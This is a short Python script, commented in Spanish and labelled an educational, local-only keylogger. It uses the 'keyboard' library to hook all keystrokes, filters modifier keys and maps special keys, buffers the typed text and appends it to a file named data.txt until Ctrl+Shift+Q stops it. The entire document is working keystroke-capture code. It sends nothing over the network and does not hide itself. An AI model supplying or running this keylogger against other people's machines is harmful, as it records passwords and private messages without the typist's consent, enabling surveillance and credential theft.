"""Keylogger educativo (solo para uso local)."""
import keyboard

BUFFER = []

IGNORAR = {
    'shift', 'right shift', 'left shift',
    'ctrl', 'right ctrl', 'left ctrl',
    'alt', 'alt gr', 'right alt', 'left alt',
    'windows', 'left windows', 'right windows',
    'caps lock', 'tab', 'esc'
}

MAPEO = {
    'space': ' ',
    'enter': '\n'
}

def escribir_archivo():
    if not BUFFER:
        return
    with open('data.txt', 'a', encoding='utf-8') as f:
        f.write(''.join(BUFFER))
    BUFFER.clear()

def on_key(event):
    # Solo procesar al PRESIONAR
    if event.event_type != 'down':
        return

    name = event.name.lower()

    # Teclas a ignorar
    if name in IGNORAR:
        return

    # Backspace: borra el último carácter del búfer
    if name == 'backspace':
        if BUFFER:
            BUFFER.pop()
        return

    # Mapeos (space, enter, etc.)
    if name in MAPEO:
        BUFFER.append(MAPEO[name])
        escribir_archivo()
        return

    # Letras, números y signos comunes
    if len(name) == 1:
        BUFFER.append(name)
        # Escribe cada cierto tamaño para no perder datos si se cierra
        if len(BUFFER) >= 50:
            escribir_archivo()
        return

    # Algunas teclas especiales: flechas, punto, coma, etc.
    especiales = {
        'decimal': '.',
        'comma': ',',
        'period': '.',
        'semicolon': ';',
        'apostrophe': "'",
        'minus': '-',
        'equal': '=',
        'slash': '/',
        'backslash': '\\',
        'left': '←',
        'right': '→',
        'up': '↑',
        'down': '↓'
    }
    if name in especiales:
        BUFFER.append(especiales[name])
        return

def stop():
    keyboard.unhook_all()
    escribir_archivo()
    print('Detenido con Ctrl+Shift+Q')

keyboard.hook(on_key)                       # registra todas las teclas
keyboard.add_hotkey('ctrl+shift+q', stop)   # tecla para detener
keyboard.wait()                              # espera hasta que llames stop
